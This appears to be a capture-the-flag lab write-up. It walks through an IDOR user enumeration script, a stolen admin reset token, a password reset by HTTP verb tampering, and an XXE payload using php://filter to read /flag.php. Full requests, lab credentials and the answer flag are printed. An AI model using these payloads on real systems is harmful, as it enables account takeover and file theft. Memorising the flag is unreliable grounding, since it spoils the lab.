Scenario

You are performing a web application penetration test for a software development company, and they task you with testing the latest build of their social networking web application. Try to utilize the various techniques you learned in this module to identify and exploit multiple vulnerabilities found in the web application.

The login details are provided in the question below.

Question 1
Try to escalate your privileges and exploit different vulnerabilities to read the flag at '/flag.php'

Authenticate to 154.57.164.80 , with user "htb-student" and password "Academy_student!"

### i started my burpsuite and put my target in the scope
### i discover IDOR in User API

API Endpoint Discovered: /api.php/user/74

Initial Request Analysis:

GET /api.php/user/74 HTTP/1.1
Host: target.com
Cookie: PHPSESSID=abc123...

Response:

{
  "uid": "74",
  "username": "htb-student", 
  "full_name": "HTB Student",
  "company": "Student"
}

### Test IDOR Vulnerability. By sending the "/api.php/user/74" to repeater

Request:
GET /api.php/user/1 HTTP/1.1
Host: 154.57.164.80:31946
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.80:31946/profile.php
Connection: keep-alive
Cookie: PHPSESSID=a183cb1m4fv4l1o42vstneg9j5; uid=52
Priority: u=4

Response:
{"uid":"1","username":"s.applewhite","full_name":"Samanta Applewhite","company":"Daniel Inc"}

### Vulnerability Confirmed: ✅ Returns data for other users without authorization

### User Enumeration & Admin Discovery
> nano idor.sh
content:

#!/bin/bash
url="http://154.57.164.75:33076"
mkdir -p responses downloads

for i in {1..100}; do
    # Save the raw response for this iteration
    curl -s "$url/api.php/user/$i" -o "responses/user_$i.json"

    # Extract links from the saved response and download them
    for link in $(cat "responses/user_$i.json"); do
        wget -q -P downloads "$url/$link"
    done
done
> chmod +x idor.sh 
> ./idor.sh
> grep -il -E "admin|administrator" responses/*.jsonsponses/*.json
responses/user_52.json
> cat responses/user_52.json
{"uid":"52","username":"a.corrales","full_name":"Amor Corrales","company":"Administrator"}
 ### Target Identified: User a.corrales (UID: 52) has Administrator privileges

 ### Token Extraction via IDOR. So i go to the burpsuite repeater, then at "GET /api.php/token/74", I change the 74 to 52

REQUEST:
 GET /api.php/token/52 HTTP/1.1
Host: 154.57.164.80:31946
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.80:31946/settings.php
Connection: keep-alive
Cookie: PHPSESSID=a183cb1m4fv4l1o42vstneg9j5; uid=74
Priority: u=4

Response
HTTP/1.1 200 OK
Date: Thu, 26 Nov 2026 11:53:12 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 48
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

{"token":"e51a85fa-17ac-11ec-8e51-e78234eb7b0c"}
### i got the token

### HTTP Verb Tampering for Authorization Bypass. Reset Password Endpoint: /reset.php

Normal POST Request Structure:

POST /reset.php HTTP/1.1
Host: 154.57.164.80:31946
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.80:31946/settings.php
Origin: http://154.57.164.80:31946
Connection: keep-alive
Cookie: PHPSESSID=a183cb1m4fv4l1o42vstneg9j5; uid=52
Priority: u=4
Content-Type: application/x-www-form-urlencoded
Content-Length: 63

uid=52&token=e51a85fa-17ac-11ec-8e51-e78234eb7b0c&password=1234
### Attempt Direct Password Reset (Fails)
### Bypass with GET Method:
Request:
GET /reset.php?uid=52&token=e51a85fa-17ac-11ec-8e51-e78234eb7b0c&password=1234 HTTP/1.1
Host: 154.57.164.80:31946
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.80:31946/settings.php
Origin: http://154.57.164.80:31946
Connection: keep-alive
Cookie: PHPSESSID=a183cb1m4fv4l1o42vstneg9j5; uid=52
Priority: u=4
### ✅ Success: Authorization bypass via HTTP verb tampering

### Admin Access & XXE Discovery
Login as Administrator

Admin Login:

Username: a.corrales
Password: 1234

New Features Unlocked:

    ✅ Administrative dashboard access
    ✅ "ADD EVENT" functionality (previously hidden)

### Discover XXE Injection Point

Event Creation Analysis:

    Navigate to ADD EVENT functionality
    Fill form with dummy data
    Intercept request in Burp Suite/Network tab

XXE Injection Point Found:

POST /addEvent.php HTTP/1.1
Host: target.com
Content-Type: application/xml
Cookie: PHPSESSID=admin_session...

<root>
    <name>Test Event</name>
    <details>Test Description</details>
    <date>2021-09-22</date>
</root>

### the Exploit

Request :
POST /addEvent.php HTTP/1.1
Host: 154.57.164.80:31946
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://154.57.164.80:31946/event.php
Content-Type: text/plain;charset=UTF-8
Content-Length: 305
Origin: http://154.57.164.80:31946
Connection: keep-alive
Cookie: PHPSESSID=a183cb1m4fv4l1o42vstneg9j5; uid=52
Priority: u=4

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE name [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=/flag.php">
]>
            <root>
            <name>&company;</name>
            <details>jdnfj</details>
            <date>2026-11-26</date>
            </root>
            
Response :

HTTP/1.1 200 OK
Date: Thu, 26 Nov 2026 12:16:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Vary: Accept-Encoding
Content-Length: 86
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

Event 'PD9waHAgJGZsYWcgPSAiSFRCe200NTczcl93M2JfNDc3NGNrM3J9IjsgPz4K' has been created.

### then i highlight the base64 encode and it show the decode in inspector
<?php $flag = "HTB{m4573r_w3b_4774ck3r}"; ?>
Answer : HTB{m4573r_w3b_4774ck3r}
